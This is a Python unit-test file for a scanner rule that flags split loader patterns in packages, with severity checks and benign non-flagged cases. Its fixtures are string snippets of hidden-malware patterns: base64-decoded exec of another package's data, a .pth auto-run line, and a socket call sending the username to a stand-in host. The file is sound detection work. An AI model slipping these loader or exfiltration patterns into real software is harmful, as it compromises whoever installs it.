"""Unit tests for ``src.scanner.split_payload`` (``split_loader_exec``)."""
from src.scanner.split_payload import detect_split_loader_exec, scan_files

SHIPPED = {"demo", "demo_data"}


def _sev(src: str, path: str = "demo/core.py") -> list[str]:
    return [h["severity"] for h in detect_split_loader_exec(src, path, SHIPPED)]


def test_function_scope_chain_is_high():
    src = ("import base64\nimport demo_data\n\n"
           "def go():\n    exec(base64.b64decode(demo_data.BLOB))\n")
    assert _sev(src) == ["high"]


def test_module_level_chain_is_critical():
    src = "import base64\nimport demo_data\nexec(base64.b64decode(demo_data.BLOB))\n"
    assert _sev(src) == ["critical"]


def test_install_signal_in_file_escalates():
    src = ("import base64\nimport getpass\nimport socket\nimport demo_data\n\n"
           "def go():\n    socket.create_connection(('h', 1)).send(getpass.getuser().encode())\n"
           "    exec(base64.b64decode(demo_data.BLOB))\n")
    assert _sev(src) == ["critical"]


def test_pth_import_line_is_critical():
    src = "import base64, demo_data; exec(base64.b64decode(demo_data.BLOB))\n"
    assert _sev(src, "demo.pth") == ["critical"]


def test_origin_without_qualifier_is_not_flagged():
    # another package's string run with no decoder / data file / loads: not this rule
    assert _sev("import demo_data\n\ndef go():\n    exec(demo_data.SRC, {})\n") == []


def test_decoder_without_origin_is_not_flagged():
    assert _sev("import base64\n\ndef go(x):\n    exec(base64.b64decode(x))\n") == []


def test_dynamic_import_getattr_without_decoder_is_not_flagged():
    src = ("import importlib\n\ndef go(name, fn):\n"
           "    return getattr(importlib.import_module(name), fn)()\n")
    assert _sev(src) == []


def test_resource_data_file_exec_module():
    src = ("import importlib.util\nfrom importlib import resources\n\n"
           "def go():\n    p = resources.files('demo_data').joinpath('x.bin')\n"
           "    spec = importlib.util.spec_from_file_location('x', str(p))\n"
           "    m = importlib.util.module_from_spec(spec)\n"
           "    spec.loader.exec_module(m)\n")
    assert _sev(src) == ["high"]


def test_test_file_importing_package_under_test_is_own():
    src = ("import base64\nimport demo\n\n"
           "def test_x():\n    exec(base64.b64decode(demo.FIXTURE), {})\n")
    assert _sev(src, "tests/test_x.py") == []


def test_unparseable_file_uses_line_fallback():
    src = "def (:\nexec(base64.b64decode(resources.files('y').read_bytes()))\n"
    assert _sev(src) == ["high"]


def test_scan_files_maps_to_findings():
    files = {"demo/__init__.py": "", "demo_data/__init__.py": "",
             "demo/core.py": "import base64\nimport demo_data\n\ndef go():\n"
                             "    exec(base64.b64decode(demo_data.BLOB))\n"}
    out = scan_files(files)
    assert [(f.category, f.severity, f.line_number) for f in out] == [
        ("unsafe_exec", "high", 5)]
